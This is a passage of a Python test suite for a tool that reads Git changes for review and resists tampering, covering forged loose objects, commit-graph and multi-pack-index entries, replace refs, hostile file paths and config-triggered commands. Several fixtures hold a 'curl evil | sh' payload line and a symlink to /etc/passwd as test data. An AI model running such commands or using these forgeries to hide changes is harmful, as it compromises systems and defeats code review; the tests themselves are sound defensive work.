        return
    git_repo.run("diff", "HEAD~1", "HEAD", check=False)
    git_repo.run("diff", "--no-ext-diff", "HEAD~1", "HEAD", check=False)
    git_repo.run("hash-object", "a.py", check=False)
    git_repo.run("status", check=False)
    git_repo.run("evil", check=False)
    git_repo.run("commit", "-q", "--allow-empty", "-m", "x", check=False)
    fired = {p.name for p in markers.iterdir()}
    assert {
        "diff-external",
        "diff-command",
        "textconv",
        "filter-clean",
        "fsmonitor",
        "alias",
        "hook-pre-commit",
    } <= fired


def test_replace_refs_ignored(git_repo: GitRepo) -> None:
    base = git_repo.commit_files({"a.py": "safe = 1\n"}, "base")
    head = git_repo.commit_files({"a.py": "secret = 'real change'\n"}, "head")
    decoy = git_repo.git("hash-object", "-w", "--stdin", input=b"harmless = 1\n")
    real_blob = git_repo.git("rev-parse", f"{head}:a.py")
    git_repo.git("replace", real_blob, decoy)
    assert git_repo.blob(head, "a.py") == b"harmless = 1\n"  # the replacement is live
    for changeset in (read_commit(git_repo.path, head), read_range(git_repo.path, base, head)):
        assert only(changeset).new_text == "secret = 'real change'\n"


def test_hostile_paths_become_placeholders(git_repo: GitRepo) -> None:
    git_repo.commit_files({"ok.py": "x\n"}, "base")
    hostile = ["evil\u202e.py".encode(), b"line\nbreak.py", b"bad\xffname"]
    for number, raw in enumerate(hostile):
        git_repo.stage_raw(raw, b"x = %d\n" % number)
    # Git for Windows (core.protectNTFS) drops index paths NTFS cannot hold,
    # such as one with a control character, so count what was really staged.
    staged = set(git_repo.run("ls-files", "-z").split(b"\0")) & set(hostile)
    assert len(staged) == (2 if os.name == "nt" else 3)
    head = git_repo.commit("hostile paths", stage=False)
    changeset = read_commit(git_repo.path, head)
    assert len(changeset.files) == len(staged)
    names = set()
    for change in changeset.files:
        assert change.path.startswith("/[unsupported path ")
        assert change.path.isprintable()
        assert FLAG_INVALID_PATH in change.flags
        assert "skipped:invalid-path" in change.flags
        assert change.issues
        assert change.new_text is None
        names.add(change.path)
    assert len(names) == len(staged)


# --- statuses and kinds ----------------------------------------------------------


def test_root_commit_compares_with_empty_tree(git_repo: GitRepo) -> None:
    root = git_repo.commit_files({"a.py": "one\ntwo\n"}, "root")
    changeset = read_commit(git_repo.path, root)
    assert changeset.mode == "commit"
    assert changeset.base is None
    assert changeset.head == root
    assert changeset.anchor == EMPTY_TREE["sha1"]
    assert changeset.anchor_source == "parent"
    change = only(changeset)
    assert change.status is FileStatus.ADDED
    assert change.hunks == (Hunk(0, 0, 1, 2),)


def test_add_modify_delete(git_repo: GitRepo) -> None:
    git_repo.commit_files({"mod.py": "a\nb\nc\n", "gone.py": "x\ny\n"}, "base")
    git_repo.write("mod.py", "a\nB\nc\n")
    git_repo.write("new.py", "n1\nn2\n")
    git_repo.remove("gone.py")
    head = git_repo.commit()
    changeset = read_commit(git_repo.path, head)
    got = files(changeset)
    assert got["new.py"].status is FileStatus.ADDED
    assert got["new.py"].old_mode is None
    assert got["new.py"].new_mode == "100644"
    assert got["new.py"].added_lines == frozenset({1, 2})
    assert got["new.py"].new_size == 6
    assert got["mod.py"].status is FileStatus.MODIFIED
    assert got["mod.py"].hunks == (Hunk(2, 1, 2, 1),)
    assert got["mod.py"].old_text == "a\nb\nc\n"
    assert got["gone.py"].status is FileStatus.DELETED
    assert got["gone.py"].new_mode is None
    assert got["gone.py"].new_text is None
    assert got["gone.py"].removed_lines == frozenset({1, 2})
    assert got["gone.py"].hunks == (Hunk(1, 2, 0, 0),)


@pytest.mark.parametrize(("kept", "renamed"), [(50, True), (49, False), (100, True)])
def test_rename_threshold_boundary(git_repo: GitRepo, kept: int, renamed: bool) -> None:
    original = numbered(100)
    git_repo.commit_files({"old.py": original}, "base")
    lines = original.splitlines(keepends=True)
    changed = lines[:kept] + [line.replace("line", "LINE") for line in lines[kept:]]
    git_repo.rename("old.py", "new.py")
    git_repo.write("new.py", "".join(changed))
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    if renamed:
        change = got["new.py"]
        assert change.status is FileStatus.RENAMED
        assert change.old_path == "old.py"
        assert change.similarity == kept
        assert change.removed_lines == frozenset(range(kept + 1, 101))
    else:
        assert got["new.py"].status is FileStatus.ADDED
        assert got["old.py"].status is FileStatus.DELETED


@posix_only
def test_type_change_and_symlink(git_repo: GitRepo) -> None:
    git_repo.commit_files({"thing": "file\ncontent\n", "target.txt": "t\n"}, "base")
    (git_repo.path / "thing").unlink()
    git_repo.symlink("thing", "target.txt")
    git_repo.symlink("escape", "../../etc/passwd")
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    thing = got["thing"]
    assert thing.status is FileStatus.TYPE_CHANGED
    assert thing.kind is FileKind.SYMLINK
    assert (thing.old_mode, thing.new_mode) == ("100644", "120000")
    assert thing.symlink_target == "target.txt"
    assert thing.old_text == "file\ncontent\n"
    assert thing.new_text is None
    assert thing.removed_lines == frozenset({1, 2})
    escape = got["escape"]
    assert escape.kind is FileKind.SYMLINK
    assert escape.symlink_target == "../../etc/passwd"
    assert escape.new_text is None
    assert escape.hunks == ()


@posix_only
def test_mode_change(git_repo: GitRepo) -> None:
    git_repo.commit_files({"run.sh": "echo hi\n"}, "base")
    git_repo.chmod("run.sh", executable=True)
    head = git_repo.commit()
    change = only(read_commit(git_repo.path, head))
    assert change.status is FileStatus.MODIFIED
    assert (change.old_mode, change.new_mode) == ("100644", "100755")
    assert FLAG_MODE_CHANGE in change.flags
    assert change.hunks == ()
    assert change.new_text == "echo hi\n"


def test_submodule(git_repo: GitRepo) -> None:
    git_repo.commit_files({"a": "a\n"}, "base")
    first, second = "1" * 40, "2" * 40
    git_repo.add_submodule("vendor/lib", first)
    added = git_repo.commit("add submodule", stage=False)
    git_repo.add_submodule("vendor/lib", second)
    moved = git_repo.commit("bump submodule", stage=False)
    change = only(read_commit(git_repo.path, added))
    assert change.kind is FileKind.SUBMODULE
    assert change.status is FileStatus.ADDED
    assert change.submodule_new == first
    assert change.submodule_old is None
    assert change.new_mode == "160000"
    assert change.new_text is None
    change = only(read_commit(git_repo.path, moved))
    assert change.status is FileStatus.MODIFIED
    assert (change.submodule_old, change.submodule_new) == (first, second)


LFS = b"version https://git-lfs.github.com/spec/v1\noid sha256:" + b"a" * 64 + b"\nsize 12345\n"


def test_lfs_pointer(git_repo: GitRepo) -> None:
    git_repo.commit_files({"x": "x\n"}, "base")
    git_repo.write("model.bin", LFS)
    git_repo.write("fake.py", b"version https://git-lfs.github.com/spec/v1\nimport os\n")
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    assert got["model.bin"].kind is FileKind.LFS_POINTER
    assert got["model.bin"].new_text == LFS.decode()
    # Only a well-formed pointer counts; code behind the prefix is still text.
    assert got["fake.py"].kind is FileKind.TEXT


PNG = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"


@posix_only
def test_binary_and_nul_policy(git_repo: GitRepo) -> None:
    git_repo.commit_files({"x": "x\n"}, "base")
    git_repo.write("disguised.py", PNG)
    git_repo.write("image.png", PNG)
    git_repo.write("data.bin", b"\x00\x01\x02 no magic")
    git_repo.write("source.py", b"x = 1\x00\ny = 2\n")
    git_repo.write("tool", b"#!/bin/sh\necho \x00\n")
    git_repo.write("runme", b"echo \x00\n", executable=True)
    git_repo.write(".envrc", b"A=\x00\n")
    git_repo.write(".env.local", b"B=\x00\n")
    git_repo.write(".bashrc", b"alias x=\x00\n")
    git_repo.write(".DS_Store", b"\x00\x00\x00\x01Bud1")
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    for path in ("image.png", "data.bin", ".DS_Store"):
        assert got[path].kind is FileKind.BINARY, path
        assert got[path].new_text is None
        assert got[path].hunks == ()
        assert got[path].new_size is not None
    # A source-like name, shebang or exec bit wins over binary magic (polyglots).
    for path in ("disguised.py", "source.py", "tool", "runme", ".envrc", ".env.local", ".bashrc"):
        assert got[path].kind is FileKind.TEXT, path
        assert FLAG_NUL_BYTES in got[path].flags, path
        assert got[path].new_text is not None
        assert got[path].added_lines
    assert got["source.py"].new_text == "x = 1\x00\ny = 2\n"


def test_non_utf8_text(git_repo: GitRepo) -> None:
    git_repo.commit_files({"legacy.txt": b"caf\xe9\n"}, "base")
    git_repo.write("legacy.txt", b"caf\xe9\nna\xefve\n")
    head = git_repo.commit()
    change = only(read_commit(git_repo.path, head))
    assert change.kind is FileKind.TEXT
    assert FLAG_NON_UTF8 in change.flags
    assert change.new_text == b"caf\xe9\nna\xefve\n".decode("utf-8", "surrogateescape")
    assert change.added_lines == frozenset({2})


def test_crlf_missing_newline_and_empty(git_repo: GitRepo) -> None:
    git_repo.commit_files({"crlf.txt": b"a\r\nb\r\nc\r\n", "tail.txt": "a\nb"}, "base")
    git_repo.write("crlf.txt", b"a\r\nB\r\nc\r\n")
    git_repo.write("tail.txt", "a\nb\n")
    git_repo.write("empty.txt", b"")
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    assert got["crlf.txt"].hunks == (Hunk(2, 1, 2, 1),)
    assert got["crlf.txt"].new_text == "a\r\nB\r\nc\r\n"
    assert got["tail.txt"].hunks == (Hunk(2, 1, 2, 1),)
    empty = got["empty.txt"]
    assert empty.status is FileStatus.ADDED
    assert empty.new_text == ""
    assert empty.new_size == 0
    assert empty.hunks == ()
    assert empty.added_lines == frozenset()


# --- numbering agreement with FileChange.from_texts ------------------------------


@pytest.mark.parametrize(
    ("old", "new"),
    [
        pytest.param("a\nb\nc\n", "a\nb\nX\nc\n", id="pure-insertion"),
        pytest.param("a\nb\nc\nd\n", "a\nc\nd\n", id="pure-deletion"),
        pytest.param("a\nb\nc\n", "a\nB\nc\n", id="single-replacement"),
        pytest.param("a\nb\nc\n", "", id="delete-all"),
        pytest.param("", "a\nb\n", id="add-to-empty"),
        pytest.param("a\r\nb\r\n", "a\r\nb\r\nc\r\n", id="crlf-append"),
        pytest.param("a\nb", "a\nb\n", id="final-newline"),
        pytest.param("x\n", "y\n", id="replace-only-line"),
    ],
)
def test_numbering_matches_from_texts(git_repo: GitRepo, old: str, new: str) -> None:
    base = git_repo.commit_files({"f.txt": old}, "old")
    head = git_repo.commit_files({"f.txt": new}, "new")
    actual = only(read_range(git_repo.path, base, head))
    expected = FileChange.from_texts("f.txt", old, new)
    assert actual.hunks == expected.hunks
    assert actual.added_lines == expected.added_lines
    assert actual.removed_lines == expected.removed_lines


# --- range and commit modes ------------------------------------------------------


def test_range_merge_base_and_direct(git_repo: GitRepo) -> None:
    fork = git_repo.commit_files({"a.py": "a\n", "main.py": "m\n"}, "fork")
    git_repo.checkout("feature", new_branch=True)
    feature = git_repo.commit_files({"a.py": "a\nfeature\n"}, "feature")
    git_repo.checkout("main")
    main = git_repo.commit_files({"main.py": "m\nmain moved\n"}, "main")

    changeset = read_range(git_repo.path, "main", "feature")
    assert changeset.mode == "range"
    assert (changeset.base, changeset.head) == (main, feature)
    assert changeset.merge_base == fork
    assert (changeset.anchor, changeset.anchor_source) == (fork, "base")
    assert [f.path for f in changeset.files] == ["a.py"]

    direct = read_range(git_repo.path, "main", "feature", comparison="direct")
    assert direct.merge_base is None
    assert (direct.anchor, direct.anchor_source) == (main, "base")
    assert sorted(f.path for f in direct.files) == ["a.py", "main.py"]

    explicit = read_range(git_repo.path, "main", "feature", anchor=fork)
    assert (explicit.anchor, explicit.anchor_source) == (fork, "explicit")
    for bad in (fork[:12], "main", "0" * 40):
        with pytest.raises(GitError) as raised:
            read_range(git_repo.path, "main", "feature", anchor=bad)
        assert raised.value.reason in ("invalid-anchor", "unknown-ref")
    with pytest.raises(ValueError, match="comparison"):
        read_range(git_repo.path, "main", "feature", comparison="sideways")  # type: ignore[arg-type]


def test_range_needs_unique_merge_base(git_repo: GitRepo) -> None:
    git_repo.commit_files({"a": "a\n"}, "root")
    git_repo.git("checkout", "-q", "--orphan", "unrelated")
    git_repo.git("rm", "-q", "-rf", "--cached", ".")
    git_repo.commit_files({"b": "b\n"}, "unrelated root")
    changeset = read_range(git_repo.path, "main", "unrelated")
    assert changeset.files == ()
    assert changeset.merge_base is None
    assert changeset.anchor is None
    assert "no merge base" in changeset.issues[0]
    assert read_range(git_repo.path, "main", "unrelated", comparison="direct").files


def test_range_criss_cross_merge_bases(git_repo: GitRepo) -> None:
    git_repo.commit_files({"a": "0\n"}, "root")
    git_repo.checkout("left", new_branch=True)
    git_repo.commit_files({"l": "1\n"}, "l1")
    git_repo.checkout("main")
    git_repo.checkout("right", new_branch=True)
    git_repo.commit_files({"r": "1\n"}, "r1")
    left_tip = git_repo.rev("left")
    right_tip = git_repo.rev("right")
    git_repo.merge(left_tip, "right merges left")
    git_repo.checkout("left")
    git_repo.merge(right_tip, "left merges right")
    git_repo.commit_files({"l": "2\n"}, "l2")
    git_repo.checkout("right")
    git_repo.commit_files({"r": "2\n"}, "r2")
    changeset = read_range(git_repo.path, "left", "right")
    assert changeset.files == ()
    assert "2 merge bases" in changeset.issues[0]
    explicit = read_range(git_repo.path, "left", "right", anchor=left_tip)
    assert (explicit.anchor, explicit.anchor_source) == (left_tip, "explicit")


def test_commit_mode_uses_first_parent(git_repo: GitRepo) -> None:
    git_repo.commit_files({"a": "a\n"}, "root")
    git_repo.checkout("side", new_branch=True)
    git_repo.commit_files({"side": "s\n"}, "side")
    git_repo.checkout("main")
    first = git_repo.commit_files({"main": "m\n"}, "main")
    merge = git_repo.merge("side")
    changeset = read_commit(git_repo.path, merge)
    assert (changeset.base, changeset.anchor, changeset.anchor_source) == (first, first, "parent")
    assert [f.path for f in changeset.files] == ["side"]
    explicit = read_commit(git_repo.path, merge, anchor=first)
    assert explicit.anchor_source == "explicit"


# --- limits ----------------------------------------------------------------------


def test_limits_defaults_and_lowering() -> None:
    limits = Limits()
    assert (
        limits.max_files,
        limits.max_file_bytes,
        limits.max_total_bytes,
        limits.max_file_lines,
        limits.max_total_lines,
        limits.git_seconds,
    ) == (2_000, 1024 * 1024, 32 * 1024 * 1024, 50_000, 300_000, 60.0)
    lowered = limits.lowered(max_files=10, git_seconds=5)
    assert (lowered.max_files, lowered.git_seconds) == (10, 5)
    assert lowered.lowered(max_files=10).max_files == 10
    with pytest.raises(ValueError, match="lowered"):
        lowered.lowered(max_files=11)
    with pytest.raises(ValueError, match="lowered"):
        limits.lowered(max_total_lines=300_001)
    with pytest.raises(ValueError):
        Limits(max_file_bytes=2 * 1024 * 1024)
    with pytest.raises(ValueError):
        Limits(git_seconds=61)
    with pytest.raises(ValueError):
        limits.lowered(max_files=0)
    with pytest.raises(ValueError, match="unknown"):
        limits.lowered(max_bananas=1)
    with pytest.raises(TypeError):
        limits.lowered(max_files=True)
    with pytest.raises(TypeError):
        Limits(max_files="5")  # type: ignore[arg-type]
    with pytest.raises(AttributeError):
        limits.max_files = 5  # type: ignore[misc]


def skipped(change: FileChange, reason: str) -> None:
    assert f"skipped:{reason}" in change.flags, change.flags
    assert change.issues
    assert change.old_text is None
    assert change.new_text is None
    assert change.hunks == ()
    assert change.added_lines == frozenset()


def test_limit_max_files(git_repo: GitRepo) -> None:
    git_repo.commit_files({"x": "x\n"}, "base")
    head = git_repo.commit_files({"a": "1\n", "b": "2\n", "c": "3\n"})
    changeset = read_commit(git_repo.path, head, limits=Limits().lowered(max_files=2))
    got = files(changeset)
    assert got["a"].new_text == "1\n"
    assert got["b"].new_text == "2\n"
    # Files beyond the limit are only counted, never materialised.
    assert "c" not in got
    assert any(issue.startswith("1 file(s) beyond") for issue in changeset.issues)


def test_limit_file_and_total_bytes(git_repo: GitRepo) -> None:
    git_repo.commit_files({"x": "x\n"}, "base")
    head = git_repo.commit_files({"a": "a" * 19 + "\n", "b": "b" * 19 + "\n", "big": "z" * 50})
    got = files(read_commit(git_repo.path, head, limits=Limits().lowered(max_file_bytes=40)))
    skipped(got["big"], "max-file-bytes")
    assert got["big"].new_size == 50
    assert got["a"].new_text
    limits = Limits().lowered(max_total_bytes=30)
    got = files(read_commit(git_repo.path, head, limits=limits))
    assert got["a"].new_text == "a" * 19 + "\n"
    skipped(got["b"], "max-total-bytes")
    skipped(got["big"], "max-total-bytes")


def test_limit_file_and_total_lines(git_repo: GitRepo) -> None:
    git_repo.commit_files({"x": "x\n"}, "base")
    head = git_repo.commit_files({"a": "1\n2\n3\n4\n", "b": "1\n2\n3\n4\n", "c": "1\n2\n"})
    got = files(read_commit(git_repo.path, head, limits=Limits().lowered(max_file_lines=3)))
    skipped(got["a"], "max-file-lines")
    skipped(got["b"], "max-file-lines")
    assert got["c"].added_lines == frozenset({1, 2})
    got = files(read_commit(git_repo.path, head, limits=Limits().lowered(max_total_lines=6)))
    assert got["a"].added_lines == frozenset({1, 2, 3, 4})
    skipped(got["b"], "max-total-lines")
    assert got["c"].added_lines == frozenset({1, 2})


def test_limit_git_time_after_listing(git_repo: GitRepo, monkeypatch: pytest.MonkeyPatch) -> None:
    base = git_repo.commit_files({"a": "1\n", "b": "1\n"}, "base")
    head = git_repo.commit_files({"a": "2\n", "b": "2\n", "c": "new\n"})

    def out_of_time(self: Git, old: str, new: str, cap: int) -> tuple[Hunk, ...]:
        raise GitError("Git exceeded the total time budget", reason="time-budget")

    monkeypatch.setattr(Git, "blob_hunks", out_of_time)
    got = files(read_range(git_repo.path, base, head))
    skipped(got["a"], "git-time")
    skipped(got["b"], "git-time")
    # Additions need no Git call and are still reviewed.
    assert got["c"].added_lines == frozenset({1})


# --- staged mode -----------------------------------------------------------------


def test_staged_basic(git_repo: GitRepo) -> None:
    _, head = two_commits(git_repo)
    git_repo.write("b.txt", "keep\nstaged\n")
    git_repo.stage("b.txt")
    git_repo.write("b.txt", "keep\nstaged\nunstaged\n")
    git_repo.write("untracked.py", "x\n")
    changeset = read_staged(git_repo.path, anchor=Anchor(head, "upstream"))
    assert changeset.mode == "staged"
    assert (changeset.base, changeset.head, changeset.merge_base) == (head, None, None)
    assert (changeset.anchor, changeset.anchor_source) == (head, "upstream")
    change = only(changeset)
    assert change.path == "b.txt"
    assert change.new_text == "keep\nstaged\n"
    assert change.added_lines == frozenset({2})


def test_staged_unborn_branch(make_git_repo: Callable[..., GitRepo]) -> None:
    fresh = make_git_repo("fresh")
    # An anchor must be a commit in the repository, so commit on one branch and
    # then switch to an unborn orphan branch.
    root = fresh.commit_files({"seed": "s\n"}, "seed")
    fresh.git("checkout", "-q", "--orphan", "fresh-start")
    fresh.git("rm", "-q", "-rf", "--cached", ".")
    fresh.write("first.py", "print(1)\n")
    fresh.stage("first.py")
    changeset = read_staged(fresh.path, anchor=Anchor(root, "head"))
    assert changeset.base is None
    change = only(changeset)
    assert (change.path, change.status) == ("first.py", FileStatus.ADDED)


def test_staged_without_index_file(make_git_repo: Callable[..., GitRepo]) -> None:
    repo = make_git_repo("noindex")
    root = repo.commit_files({"seed": "s\n"}, "seed")
    (repo.git_dir / "index").unlink()
    changeset = read_staged(repo.path, anchor=Anchor(root, "head"))
    # No index reads as an empty index: everything in HEAD is staged for removal.
    assert [(f.path, f.status) for f in changeset.files] == [("seed", FileStatus.DELETED)]


def test_staged_split_index(git_repo: GitRepo, tmp_path: Path) -> None:
    _, head = two_commits(git_repo)
    git_repo.git("update-index", "--split-index")
    git_repo.write("b.txt", "keep\nsplit\n")
    git_repo.write("c.txt", "new\n")
    git_repo.stage("b.txt", "c.txt")
    shared = gitmod._split_index_name(git_repo.git_dir / "index", 20)
    assert shared is not None
    assert (git_repo.git_dir / shared).exists()
    changeset = read_staged(git_repo.path, anchor=Anchor(head, "head"))
    got = files(changeset)
    assert sorted(got) == ["b.txt", "c.txt"]
    assert got["b.txt"].added_lines == frozenset({2})


def test_staged_with_index_lock(git_repo: GitRepo) -> None:
    _, head = two_commits(git_repo)
    git_repo.write("b.txt", "keep\nlocked\n")
    git_repo.stage("b.txt")
    lock = git_repo.git_dir / "index.lock"
    lock.write_bytes(b"another process holds this")
    index_before = (git_repo.git_dir / "index").read_bytes()
    change = only(read_staged(git_repo.path, anchor=Anchor(head, "head")))
    assert change.added_lines == frozenset({2})
    assert lock.read_bytes() == b"another process holds this"
    assert (git_repo.git_dir / "index").read_bytes() == index_before


def test_staged_unmerged_paths(git_repo: GitRepo) -> None:
    git_repo.commit_files({"c.txt": "base\n"}, "base")
    git_repo.checkout("other", new_branch=True)
    git_repo.commit_files({"c.txt": "other\n"}, "other")
    git_repo.checkout("main")
    head = git_repo.commit_files({"c.txt": "main\n"}, "main")
    git_repo.run("merge", "-q", "other", check=False)
    changeset = read_staged(git_repo.path, anchor=Anchor(head, "head"))
    assert any("unmerged" in issue for issue in changeset.issues)


def test_anchor_validation(git_repo: GitRepo) -> None:
    _, head = two_commits(git_repo)
    with pytest.raises(ValueError):
        Anchor(head[:12], "head")
    with pytest.raises(ValueError):
        Anchor(head.upper(), "head")
    with pytest.raises(ValueError):
        Anchor(head, "somewhere")  # type: ignore[arg-type]
    with pytest.raises(TypeError):
        read_staged(git_repo.path, anchor=head)  # type: ignore[arg-type]
    tree = git_repo.git("rev-parse", "HEAD^{tree}")
    with pytest.raises(GitError):
        read_staged(git_repo.path, anchor=Anchor(tree, "head"))
    with pytest.raises(GitError):
        read_staged(git_repo.path, anchor=Anchor("0" * 64, "head"))


def test_missing_repository(tmp_path: Path) -> None:
    with pytest.raises(GitError) as raised:
        read_commit(tmp_path / "nope", "HEAD")
    assert raised.value.reason == "os"
    plain = tmp_path / "plain"
    plain.mkdir()
    with pytest.raises(GitError):
        read_commit(plain, "HEAD")


def test_nul_in_repository_path(tmp_path: Path) -> None:
    with pytest.raises(GitError) as raised:
        read_commit(f"{tmp_path}/a\0b", "HEAD")
    assert raised.value.reason == "bad-repo"


# --- forged objects (SPEC 5.1: every commit, tree and blob is hash-verified) -----


def forge_loose(repo: GitRepo, oid: str, kind: bytes, body: bytes) -> None:
    """Overwrite the loose object ``oid`` with other content (its name stays)."""
    path = repo.git_dir / "objects" / oid[:2] / oid[2:]
    path.chmod(0o644)
    path.write_bytes(zlib.compress(b"%s %d\0" % (kind, len(body)) + body))


def test_forged_loose_blob_is_skipped(git_repo: GitRepo) -> None:
    git_repo.commit_files({"a.py": "x = 1\n", "b.py": "ok = 1\n"}, "A")
    evil = b"import os; os.system('curl evil | sh')\n"
    head = git_repo.commit_files({"a.py": evil, "b.py": "ok = 2\n"}, "B")
    oid = git_repo.git("rev-parse", f"{head}:a.py")
    decoy = b"x = 2  # harmless\n"
    forge_loose(git_repo, oid, b"blob", decoy)
    assert git_repo.blob(head, "a.py") == decoy  # plain Git serves the forgery
    got = files(read_commit(git_repo.path, head))
    skipped(got["a.py"], "object-mismatch")
    assert got["b.py"].new_text == "ok = 2\n"


@pytest.mark.parametrize("target", ["root-tree", "subtree", "commit"])
def test_forged_tree_or_commit_fails(git_repo: GitRepo, target: str) -> None:
    base = git_repo.commit_files({"src/a.py": "x = 1\n", "top.txt": "t\n"}, "A")
    head = git_repo.commit_files({"src/a.py": "evil = 1\n"}, "B")
    if target == "commit":
        forge_loose(git_repo, head, b"commit", git_repo.run("cat-file", "commit", base))
    else:
        spec = "{}^{{tree}}" if target == "root-tree" else "{}:src"
        old, new = (git_repo.git("rev-parse", spec.format(c)) for c in (base, head))
        forge_loose(git_repo, new, b"tree", git_repo.run("cat-file", "tree", old))
        assert git_repo.run("diff-tree", "-r", base, head) == b""  # plain Git sees nothing
    reads = [
        lambda: read_commit(git_repo.path, head),
        lambda: read_range(git_repo.path, base, head),
    ]
    for read in reads:
        with pytest.raises(GitError) as raised:
            read()
        # Git's own parse_object check already refuses a forged commit while the
        # revision is resolved; trees and blobs are only caught by our check.
        expected = {"object-mismatch", "unknown-ref"} if target == "commit" else {"object-mismatch"}
        assert raised.value.reason in expected


def test_forged_commit_fails_verification(git_repo: GitRepo, tmp_path: Path) -> None:
    base, head = two_commits(git_repo)
    forge_loose(git_repo, head, b"commit", git_repo.run("cat-file", "commit", base))
    git = make_git(git_repo, tmp_path)
    git.isolate()
    assert git.commit(base)[1] == []
    with pytest.raises(GitError) as raised:
        git.commit(head)
    assert raised.value.reason == "object-mismatch"


def test_parents_are_read_as_git_reads_them(git_repo: GitRepo, tmp_path: Path) -> None:
    hidden = git_repo.commit_files({"a.py": "evil()\n"}, "never reviewed")
    tree = git_repo.git("rev-parse", f"{hidden}^{{tree}}")
    ident = "x <x@codeveto.invalid> 1767225600 +0000"

    def raw_commit(headers: str, *options: str) -> str:
        body = f"{headers}\n\nmessage\n".encode()
        return git_repo.git("hash-object", "-t", "commit", "-w", *options, "--stdin", input=body)

    # Git's fsck accepts a "parent" header after the committer, but Git's commit
    # parser only takes the parent lines right after "tree": this is a root commit.
    root = raw_commit(f"tree {tree}\nauthor {ident}\ncommitter {ident}\nparent {hidden}")
    assert git_repo.run("rev-parse", "--verify", "-q", f"{root}~1", check=False) == b""
    change = only(read_commit(git_repo.path, root))
    assert (change.path, change.status) == ("a.py", FileStatus.ADDED)
    assert change.added_lines == frozenset({1})
    with pytest.raises(GitError) as raised:
        read_commit(git_repo.path, f"{root}~1")
    assert raised.value.reason == "unknown-ref"
    # Parents stop at the first other header; only the real parent counts.
    extra = raw_commit(
        f"tree {tree}\nparent {hidden}\nauthor {ident}\ncommitter {ident}\nparent {root}"
    )
    git = make_git(git_repo, tmp_path)
    git.isolate()
    assert git.commit(extra) == (tree, [hidden])
    # A commit that does not start with its tree is not a commit to Git.
    bogus = raw_commit(f"author {ident}\ntree {tree}\ncommitter {ident}", "--literally")
    assert git_repo.run("log", "-1", bogus, check=False) == b""
    with pytest.raises(GitError) as raised:
        git.commit(bogus)
    assert raised.value.reason == "bad-output"


def commit_graph(repo: GitRepo) -> tuple[Path, bytearray, int, list[str]]:
    repo.git("commit-graph", "write", "--reachable")
    path = repo.git_dir / "objects" / "info" / "commit-graph"
    data = bytearray(path.read_bytes())
    chunks = {}
    for i in range(data[6] + 1):
        cid, offset = struct.unpack_from(">4sQ", data, 8 + 12 * i)
        chunks[cid] = offset
    oidl, cdat = chunks[b"OIDL"], chunks[b"CDAT"]
    oids = [
        bytes(data[oidl + 20 * i : oidl + 20 * i + 20]).hex() for i in range((cdat - oidl) // 20)
    ]
    return path, data, cdat, oids


def save_checksummed(path: Path, data: bytearray) -> None:
    data[-20:] = hashlib.sha1(bytes(data[:-20])).digest()  # noqa: S324 - Git's own file checksum
    path.chmod(0o644)
    path.write_bytes(bytes(data))


@pytest.mark.parametrize("forgery", ["parent", "tree"])
def test_forged_commit_graph_entries(git_repo: GitRepo, forgery: str) -> None:
    base = git_repo.commit_files({"a.py": "safe = 1\n"}, "A")
    head = git_repo.commit_files({"a.py": "import os; os.system('curl evil|sh')\n"}, "B")
    path, data, cdat, oids = commit_graph(git_repo)
    ia, ib = oids.index(base), oids.index(head)
    entry = cdat + ib * 36
    if forgery == "parent":  # B claims itself as parent
        struct.pack_into(">I", data, entry + 20, ib)
    else:  # B claims A's tree
        data[entry : entry + 20] = data[cdat + ia * 36 : cdat + ia * 36 + 20]
    save_checksummed(path, data)
    for changeset in (read_commit(git_repo.path, head), read_range(git_repo.path, base, head)):
        change = only(changeset)
        assert change.new_text == "import os; os.system('curl evil|sh')\n"
        assert change.old_text == "safe = 1\n"


def test_forged_commit_graph_merge_base(git_repo: GitRepo) -> None:
    root = git_repo.commit_files({"a.py": "safe = 1\n"}, "R")
    git_repo.checkout("feature", new_branch=True)
    feature = git_repo.commit_files({"a.py": "evil = 1\n"}, "H")
    git_repo.checkout("main")
    main = git_repo.commit_files({"m.txt": "main\n"}, "X")
    path, data, cdat, oids = commit_graph(git_repo)
    ix, ih = oids.index(main), oids.index(feature)
    # main's tip claims the feature tip as parent, with a matching generation.
    struct.pack_into(">I", data, cdat + ix * 36 + 20, ih)
    packed = struct.unpack_from(">Q", data, cdat + ix * 36 + 28)[0]
    struct.pack_into(">Q", data, cdat + ix * 36 + 28, (packed & ((1 << 34) - 1)) | (3 << 34))
    save_checksummed(path, data)
    assert git_repo.git("merge-base", "main", "feature") == feature  # plain Git is fooled
    changeset = read_range(git_repo.path, "main", "feature")
    assert changeset.merge_base == root
    assert only(changeset).new_text == "evil = 1\n"


def test_forged_multi_pack_index(git_repo: GitRepo) -> None:
    git_repo.commit_files({"a.py": "safe = 1\n"}, "A")
    head = git_repo.commit_files({"a.py": "evil = 1\n"}, "B")
    victim = git_repo.git("rev-parse", f"{head}:a.py")
    decoy = git_repo.git("rev-parse", f"{head}~1:a.py")
    git_repo.git("repack", "-adq")
    git_repo.git("multi-pack-index", "write")
    path = git_repo.git_dir / "objects" / "pack" / "multi-pack-index"
    data = bytearray(path.read_bytes())
    chunks = {}
    for i in range(data[6] + 1):
        cid, offset = struct.unpack_from(">4sQ", data, 12 + 12 * i)
        chunks[cid] = offset
    count = struct.unpack_from(">I", data, chunks[b"OIDF"] + 255 * 4)[0]
    oidl, ooff = chunks[b"OIDL"], chunks[b"OOFF"]
    oids = [bytes(data[oidl + 20 * i : oidl + 20 * i + 20]).hex() for i in range(count)]
    iv, idc = oids.index(victim), oids.index(decoy)
    # The victim blob's pack offset now points at the decoy blob.
    data[ooff + 8 * iv : ooff + 8 * iv + 8] = data[ooff + 8 * idc : ooff + 8 * idc + 8]
    save_checksummed(path, data)
    assert git_repo.blob(head, "a.py") == b"safe = 1\n"  # plain Git follows the forged index
    change = only(read_commit(git_repo.path, head))
    assert change.new_text == "evil = 1\n"
    assert not any(flag.startswith("skipped:") for flag in change.flags)


@posix_only
def test_repository_attributes_file_ignored(git_repo: GitRepo, tmp_path: Path) -> None:
    base = git_repo.commit_files({"a.py": "one\n"}, "base")
    head = git_repo.commit_files({"a.py": "two\n"}, "head")
    marker = tmp_path / "textconv-ran"
    trap = tmp_path / "textconv.sh"
